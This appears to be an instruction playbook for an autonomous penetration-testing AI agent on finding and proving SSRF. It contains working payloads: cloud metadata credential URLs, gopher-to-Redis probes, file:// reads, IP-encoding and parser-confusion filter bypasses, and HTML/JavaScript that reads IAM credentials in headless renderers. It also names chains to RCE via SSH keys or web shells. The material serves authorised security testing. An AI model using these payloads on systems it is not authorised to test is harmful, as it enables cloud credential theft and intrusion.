---
name: ssrf
description: Server-Side Request Forgery (SSRF) testing covering cloud metadata, allowlist bypasses, and internal services
class: ssrf
recipe: ssrf
tier: core
display_name: SSRF (Server-Side Request Forgery - Cloud Metadata, Internal Pivot)
cwe:
- 918
keywords:
- ssrf
- server-side request forgery
- server side request forgery
- metadata injection
- 169.254.169.254
- internal port scan
- internal network access
closure: every URL-fetch sink enforces an allowlist that blocks metadata, RFC1918, and loopback targets on all reachable paths, or the fetch is proven
---
# Server-Side Request Forgery (SSRF) Specialist Playbook

Server-Side Request Forgery occurs when a server application makes HTTP requests to an arbitrary
domain or internal address specified by the user. As an autonomous penetration testing agent, your
objective is to discover, validate, and document SSRF vulnerabilities that expose internal network
services, cloud metadata, or local files, while avoiding false positives from ordinary external
fetches.

## Core Rules for the Agent

1. **Outbound External Fetch is NOT Vulnerability Proof**:
   Observing the server fetch a public internet URL (e.g. fetching an avatar or preview image) is
   expected application functionality. To report SSRF, you MUST prove access to:
   - Internal cloud metadata endpoints (`169.254.169.254`, `metadata.google.internal`).
   - Loopback or RFC1918 private network addresses (`127.0.0.1`, `10.0.0.0/8`, `172.16.0.0/12`,
     `192.168.0.0/16`).
   - Local services or protocols (`file://`, `gopher://`, `dict://`).
   - OR demonstrate significant differential response behavior between accessible and restricted
     internal ports.
2. **Use Deterministic Verification Oracles**:
   - For **Content-Reflected SSRF**: Verify presence of internal response headers, metadata keys,
     or system file markers.
   - For **Blind Differential SSRF**: Use `verify_boolean_differential` to prove distinguishing
     responses between open internal services, closed ports, and filtered addresses.
   - For **Timing Differentials**: Use `verify_timing_differential` to verify connection timeouts
     on filtered internal IP ranges.
3. **Capture Exact HTTP Exchange IDs**:
   Always record the Caido `request_id` via `repeat_request` for the baseline probe and the
   internal target probe.

---

## 1. Attack Surface & Parameter Sinks

Search Caido request logs (`list_requests`, `view_request`) for endpoints accepting URLs, domains,
IPs, or file locations:

- **Webhooks & Callback URLs**: Integrations (`/api/webhooks`, `/api/integrations/register`,
  `/notifications/endpoint`).
- **File & Media Importers**: Import by URL (`/import/avatar?url=`, `/upload/remote?src=`,
  `/documents/fetch?link=`).
- **Preview & Proxy Services**: Link unfurling, Open Graph cards (`/preview?target=`,
  `/proxy?url=`, `/oembed?url=`).
- **Document & PDF Renderers**: HTML-to-PDF utilities (`/export/pdf?url=`, `/print?page=`, `/render/invoice`).
- **Headless Browser & Screenshot Engines**: Puppeteer, Playwright, Chromium DevTools, wkhtmltopdf, WeasyPrint, PrinceXML capturing webpage previews or rendering reports.
- **OAuth & SSO Providers**: Dynamic issuer discovery (`/.well-known/openid-configuration`,
  `jwks_uri`, `redirect_uri`).

---

## 2. High-Value Targets & Probes

### Step 1: Cloud Provider Metadata Endpoints
Cloud metadata endpoints provide instance identity, network topology, and temporary IAM/OAuth
credentials:

1. **AWS EC2 / ECS (IMDSv1)**:
   - Endpoint: `http://169.254.169.254/latest/meta-data/`
   - High-Value Paths:
     - `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
     - `http://169.254.169.254/latest/user-data`
   - ECS Task Credentials: `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`
2. **AWS EC2 (IMDSv2)**:
   - Requires session token via `PUT /latest/api/token` with header
     `X-aws-ec2-metadata-token-ttl-seconds: 21600`.
   - If the SSRF sink allows custom HTTP methods and headers, request the token and pass it as
     `X-aws-ec2-metadata-token`.
3. **Google Cloud Platform (GCP)**:
   - Endpoint: `http://metadata.google.internal/computeMetadata/v1/`
   - Required Header: `Metadata-Flavor: Google`
   - High-Value Paths:
     - `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`
4. **Microsoft Azure**:
   - Endpoint: `http://169.254.169.254/metadata/instance?api-version=2021-02-01`
   - Required Header: `Metadata: true` **and no `X-Forwarded-For`** — both conditions, or the request is refused
   - High-Value Paths:
     - `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/`
5. **Oracle OCI** — probe BOTH paths, in this order:
   - `http://169.254.169.254/opc/v2/instance/` with `Authorization: Bearer Oracle` (the documented modern endpoint)
   - `http://192.0.0.192/latest/` (legacy; disabled on migrated tenancies and answers 404)
   - Probing only `192.0.0.192` reports a false negative on every modern OCI instance, and probing only
     `169.254.169.254` misses un-migrated fleets. The 192.0.0.192 omission is exactly CVE-2026-67620 (Flowise).
6. **Alibaba Cloud** — `http://100.100.100.200/latest/meta-data/instance-id`; hardened hosts require
   `PUT /latest/api/token` with `X-aliyun-ecs-metadata-token-ttl-seconds`, then the token header on the GET.
7. **DigitalOcean** — `http://169.254.169.254/metadata/v1/` (no auth); `/metadata/v1/user-data` often
   contains cloud-init secrets.
8. **AWS over IPv6** — `http://[fd00:ec2::254]/latest/meta-data/`; a deny-list that only greps for
   `169.254` misses this entirely.

### Step 1b: A 401 or 403 from metadata is a FINDING, not a negative
On a hardened host the bare GET returns **401** (AWS IMDSv2 required), **403** (GCP without
`Metadata-Flavor: Google`) or **400** (Azure without `Metadata: true`). Each of those proves the sink
reached link-local and that the only missing piece is method or header control. Record it as a partial
with the quoted status and message, then try to supply the header through the sink (JSON body reflection,
redirect to a host you control that echoes headers, header-injecting upstream) before closing the line.
If the sink forwards only the URL and never headers, GCP and Azure are **unreadable by construction** —
that is the kill to record, not "not vulnerable".

### Step 2: Loopback & Internal Service Enumeration
When cloud metadata is blocked or the host is bare-metal, probe internal services. Prove reach with a
**benign** internal read, never by dumping credentials: an `i-...` instance-id, a product banner, or
`http://127.0.0.1:10255/pods` (read-only, no creds). One instance-id proves link-local reach without
exfiltrating anything, and it keeps the finding inside the authorization boundary.


- **Loopback HTTP**: `http://127.0.0.1/`, `http://localhost/`, `http://127.0.0.1:8080/`,
  `http://127.0.0.1:3000/`.
- **Redis**: `http://127.0.0.1:6379/` or `gopher://127.0.0.1:6379/_INFO%0d%0aQUIT%0d%0a`.
- **Elasticsearch**: `http://127.0.0.1:9200/_cat/indices` or `http://127.0.0.1:9200/`.
- **Docker API**: `http://127.0.0.1:2375/v1.24/containers/json`.
- **Kubernetes Kubelet**: `http://127.0.0.1:10255/pods` (read-only) or
  `https://kubernetes.default.svc/`.

### Step 3: Alternative URI Schemes & Protocol Smuggling
If the underlying HTTP client supports alternate protocols:

- **Local File Inclusion**: `file:///etc/passwd` or `file:///c:/windows/win.ini`.
- **Gopher Protocol**: `gopher://127.0.0.1:6379/_...` (raw TCP payload injection).
- **Dict Protocol**: `dict://127.0.0.1:11211/stat` (Memcached inspection).

---

## 3. Autonomous Metis Tool Orchestration for SSRF in Mature Programs

In enterprise cloud environments, egress proxies and WAFs inspect hostnames and IP blocks. Autonomous agents must systematically apply mutation engines, zonal transmutation, and OAST verification.

### 1. Autonomous WAF Evasion Engine
When a filter blocks standard IP addresses:
- Craft alternative IP representations in custom scripts (decimal `http://2130706433/`, hex `http://0x7f000001/`, octal, or DNS rebinding).
- Replay the generated evasion variants:
  - **Decimal Notation**: `http://2130706433/` (`127.0.0.1`) or `http://2852039166/` (`169.254.169.254`)
  - **Hexadecimal Notation**: `http://0x7f000001/` or `http://0xa9fea9fe/`
  - **Octal Notation**: `http://017700000001/` or `http://025177524776/`
  - **IPv6 Mapped Format**: `http://[::ffff:127.0.0.1]/`, `http://[::ffff:169.254.169.254]/`
  - **IPv6 transition forms** (the 2026 bypass class): `http://[64:ff9b::a9fe:a9fe]/` (NAT64 of
    169.254.169.254) and `http://[2002:a9fe:a9fe::]/` (6to4). GHSA-cqp8-fcvh-x7r3 (pydantic-ai) bypassed a
    metadata blocklist with exactly IPv4-mapped, 6to4 and NAT64 wrappers, so a v4-only deny-list is the
    finding to test.
  - **Unspecified address**: `http://0.0.0.0/`, `http://[::]/`, `http://0/` — on Linux a local bind on
    0.0.0.0 is reachable this way.
  - **Wildcard DNS / Rebinding**: `http://127.0.0.1.nip.io`
  - **Enclosed alphanumerics**: `http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/` and fullwidth digits `http://１２７.０.０.１/`
    (NFKC folds both; a byte-comparing validator sees only non-ASCII)

  The probe set is not "the encoding list" — it is **one probe per parser layer**: the validator's parser,
  the resolver, and the connecting client. Three parsers, three chances to disagree. Send `0x7f000001` and
  read which form the error echoes: the literal (string compare) or `127.0.0.1` (resolved compare) tells you
  which layer you are attacking next.

### 2. HTTP Zonal Transmutation
- When URL parameters inside JSON bodies are blocked by API firewalls:
  - Call `repeat_request(request_id, modifications={"transmute_zone": "multipart"})`.
  - Transmuting JSON requests to multipart form data routes the URL parameter through different body parsers, bypassing edge JSON inspection.

### 3. Out-of-Band Listener Configuration
- For blind SSRF where response content is not reflected:
  - Invoke `configure_callback_endpoint()` to generate a dedicated listener.
  - Automatically selects transport based on target scope:
    - **Remote targets (Public Bug Bounty / Cloud Apps)**: Uses `interactsh` transport, generating real internet-routable public OAST URLs (`https://<correlation-token>.<domain>/<path>`) and DNS listeners. Works seamlessly through NAT/firewalls without local ports.
    - **Local lab targets (127.0.0.1 / Docker / Private IPs)**: Uses `local` transport with direct HTTP callback listeners and `host.docker.internal` gateways.
  - Optional transport override: `configure_callback_endpoint(transport="interactsh")` or `configure_callback_endpoint(transport="local")`.
  - Submit the callback URL to the SSRF sink.
  - Verify interaction using `check_callback_hits(token_filter=callback_token)` (polls both local listeners and remote Interactsh collaborator sessions on demand).

---

## 4. Defense Evasion & Allowlist Bypasses

When the application implements URL filters or IP allowlists:

### Technique 1: Chaining with Open Redirect (XBOW Recipe)
If the application only allows fetching URLs matching `https://example.com/*`:
1. Find an Open Redirect on `https://example.com/oauth/callback?next=...` or
   `https://example.com/redirect?url=...`.
2. Record `record_primitive(primitive_type="open_redirect", value=redirect_url, source_surface=redirect_endpoint, description="Open redirect on allowlisted domain")`.
3. Synthesize the attack chain via `synthesize_attack_chains`.
4. Supply `https://example.com/redirect?url=http://169.254.169.254/latest/meta-data/`.
   Many backend HTTP libraries follow 301/302 redirects automatically without re-validating the
   target destination against the initial allowlist.

### Technique 2: Alternative IP Formats & Encodings
URL parsers often fail to recognize alternative numerical representations of loopback and metadata addresses:
- **Zero Loopback (`0.0.0.0` or `http://0/`)**: In Linux environments, connecting to `0.0.0.0` routes directly to `127.0.0.1` while evading `^127\.` regex filters.
- **Short Decimal Loopback**: `http://127.1/` or `http://127.0.1/`
- **Decimal Notation**: `http://2130706433/` (`127 * 2^24 + 1`) or `http://2852039166/` (`169.254.169.254`)
- **Hexadecimal Notation**: `http://0x7f000001/` or `http://0x7f.0.0.1/` or `http://0xa9fea9fe/`
- **Octal Notation**: `http://017700000001/` or `http://0177.0.0.1/` or `http://025177524776/`
- **IPv6 Loopback**: `http://[::1]/` or `http://[::ffff:127.0.0.1]/` or `http://[0:0:0:0:0:ffff:127.0.0.1]/`

### Technique 3: Headless Browser & Document Rendering SSRF
When an application converts user-supplied HTML or Markdown into PDF/images (using Puppeteer, Chromium, wkhtmltopdf, WeasyPrint):
1. **HTML Element Injection**:
   - `iframe` injection: `<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>`
   - `link` attachment: `<link rel="attachment" href="file:///etc/passwd">`
   - Image rendering: `<img src="http://169.254.169.254/latest/meta-data/">`
   - SVG XML entities: `<svg><image href="http://169.254.169.254/latest/meta-data/iam/security-credentials/"/></svg>`
2. **JavaScript Execution in Render Context**:
   If the headless browser executes client-side JavaScript before printing:
   ```html
   <script>
     var xhr = new XMLHttpRequest();
     xhr.open('GET', 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', false);
     xhr.send();
     document.write('<pre>' + xhr.responseText + '</pre>');
   </script>
   ```
   Inspect the resulting rendered PDF for reflected AWS/GCP metadata credentials or local file contents.

### Technique 4: URL Parser Confusion & Delimiters
Differentials between the validation library and the backend HTTP client:
- **Userinfo Trick**: `http://whitelisted.com@127.0.0.1/` or `http://expected-host.com:password@127.0.0.1/`. The parser considers `whitelisted.com` the host, while the HTTP fetcher connects to `127.0.0.1`.
- **Hash / Fragment Truncation**: `http://127.0.0.1#whitelisted.com` or `http://127.0.0.1?@whitelisted.com`.
- **DNS Pinning / Wildcard Rebinding**: `http://127.0.0.1.nip.io` or `http://localtest.me` or `http://7f000001.c0a80101.rbndr.us`.
- **Scheme-less URLs**: `//127.0.0.1/` (relies on client defaulting to `http:`).
- **IMDSv2 Handling**: If custom headers are injectable or method can be set to `PUT`:
  1. Retrieve token: `PUT http://169.254.169.254/latest/api/token` with header `X-aws-ec2-metadata-token-ttl-seconds: 21600`.
  2. Request metadata: `GET http://169.254.169.254/latest/meta-data/` with header `X-aws-ec2-metadata-token: <TOKEN>`.

> [!TIP]
> **Targeted SSRF Probing**: Write a custom Python script in `/workspace` (using `httpx` or `requests`) to test IMDSv1, loopback variations (`127.0.0.1`, `0.0.0.0`, `127.1`, `[::1]`), DNS rebinding, and open redirects sequentially.

---

## 4. Exploitation & Chaining

1. **SSRF to Cloud Account Takeover (Critical)**:
   Extract temporary AWS IAM keys (`AccessKeyId`, `SecretAccessKey`, `Token`) or GCP access tokens
   from metadata and record as `credentials_extracted` primitive.
2. **SSRF to Localhost RCE (Critical)**:
   Chain SSRF with an unauthenticated internal service (e.g. sending a Gopher payload to Redis to
   write an authorized SSH key or web shell).
3. **SSRF to Internal Microservice Pivoting (High)**:
   Enumerate internal microservices, bypass gateway authentication, and read sensitive internal
   APIs.

---

---

## 5. Webhook & Integration SSRF Protocol (Avoiding the Dormant Trigger Trap)

In enterprise SaaS platforms, webhook endpoints and cloud connector configurations often validate destination URLs at configuration time and defer delivery to an asynchronous worker queue.

### 1. Ineffective URL Validation Is a Confirmed Vulnerability
If an application accepts and persists internal-shaped destinations (`http://127.0.0.1:80/`, `http://169.254.169.254/latest/meta-data/`, `http://[::1]/`, or DNS rebinding / prefix bypasses) because the validator fails to resolve DNS or only checks syntax:
- This is a confirmed **CWE-20 / CWE-918 (SSRF Filter Bypass)** defect.
- **NEVER** silently discard this defect or report zero findings just because automated delivery did not immediately occur.

### 2. Multi-Vector Event Triggering
When asset-creation events are disabled or restricted by account tier (e.g. unlicensed free tier):
1. **Probe Alternative Event Sinks**: Webhooks often subscribe to multiple event classes. Trigger:
   - User profile or organization name updates.
   - Team member invitations or role assignments.
   - Bulk export start / completion notifications.
   - Dedicated webhook test mutations (e.g. `testWebhook`, `pingIntegration`).
   - Intentionally triggered application errors or alert thresholds.
2. **Collaborative Human Handoff (`wait_for_user`)**:
   If the test accounts lack tier permissions to emit events:
   - Invoke `wait_for_user`:
     ```json
     wait_for_user(prompt="Webhook destination validator accepted loopback/internal IP addresses (SSRF filter bypass confirmed). However, this free-tier account cannot trigger asset scan events. Please trigger an event from a licensed tenant or supply an active webhook event.")
     ```
3. **SSRF Boundary Testing via Custom Scripts**:
   For any request parameter that accepts URLs or webhooks (e.g. `webhook_url`, `url`, `target`):
   - Use `configure_callback_endpoint` to obtain an OOB collaborator listener.
   - Write a custom Python script in `/workspace` to probe alternative IP notations (`2130706433`, `0x7f000001`, `127.0.0.1.nip.io`), HTTP 302 redirect following to internal metadata, and local listener URLs.
   - Poll interactions with `check_callback_hits`.

4. **Calibrated Reporting**:
   If event delivery remains blocked by licensing or environment restrictions:
   - Report the finding as **Medium** severity: `Server-Side Request Forgery Filter Bypass in Webhook Destination Validation` (`CWE-918` / `CWE-20`).
   - Document the exact payload accepted, the lack of DNS resolution, and the persistence in the webhook store.

## 6. What No Longer Works (do not spend budget)

These appeared in every SSRF wordlist and are now mostly dead. Keep them as *fingerprints*, not as
payloads: a block on them tells you which version of the guard you are facing.

- **A bare decimal/hex/octal IP against a modern validator.** `2130706433`, `0x7f000001`, `017700000001`
  are refused by any validator that calls `inet_pton` on the parsed host. They still work against a
  *string-matching* validator, which is why one probe (S2) stays in the ladder — but do not grind variants
  after the first one is refused.
- **`169.254.169.254/latest/meta-data/` as the opening probe.** IMDSv2 is the default on new AWS launches,
  so this returns 401. Treat 401 as a partial finding and move to the token flow; do not record it as
  "metadata blocked".
- **`file://` against Java `HttpURLConnection` or OkHttp.** Neither implements it by default. Probe it anyway
  on a JVM target, but do not assume a `file://` block means the sink is safe — the same sink may still do
  `gopher://` if it delegates to a client that supports it.
- **`http://localhost` as the only loopback probe.** `/etc/hosts` overrides, container DNS and IPv6 make
  `localhost` unreliable; always pair it with `127.0.0.1`, `[::1]` and `0.0.0.0`.
- **Reading `security-credentials` to "prove" SSRF.** That is credential exfiltration. `instance-id` proves
  the same link-local reach and stays inside a read-once, proof-minimal boundary.
- **Discarding error bodies.** The most common harness fault in this class: an "empty" 404 that actually
  carried the provider marker or stack trace. Replay every negative with error bodies preserved
  (`curl --fail-with-body`, or read the exception's response stream) before recording it.

---

## 7. Verification Checklist Before Reporting

Before calling `create_vulnerability_report`, ensure your proof meets the highest evidentiary standard:

- [ ] **Demonstrated Internal Reach**: Show proof of accessing internal metadata, loopback services,
      private RFC1918 IPs, or local files (not merely an external public URL).
- [ ] **Differential Response Proof**: If blind SSRF, provide clear differential evidence (e.g.
      status code, response time, or response length difference between open vs closed internal ports)
      verified with `verify_boolean_differential` or `verify_timing_differential`.
- [ ] **HTTP Exchange IDs**: Attach Caido exchange IDs (`http_exchange_ids=[...]`).
- [ ] **Evasion Methodology**: Document the exact bypass used (e.g. decimal IP, open redirect chain).
- [ ] **CWE Tagging**: Set `cwe="CWE-918"`.
- [ ] **Second-order reach**: if the sink is a saved destination (webhook, integration, import source),
      prove delivery by observing a callback on a destination you control — a stored internal URL that never
      fires is a validation bug at medium severity, not an SSRF at high.
- [ ] **Header vs URL control stated explicitly**: say whether the sink forwards headers. It decides whether
      GCP/Azure metadata was ever readable and therefore whether "no metadata" means blocked or unreachable.
- [ ] **Family coverage noted**: if you proved loopback, state whether IPv6, 6to4 and NAT64 forms were also
      refused. A v4-only guard is a bypass waiting to happen and belongs in the report's remediation.
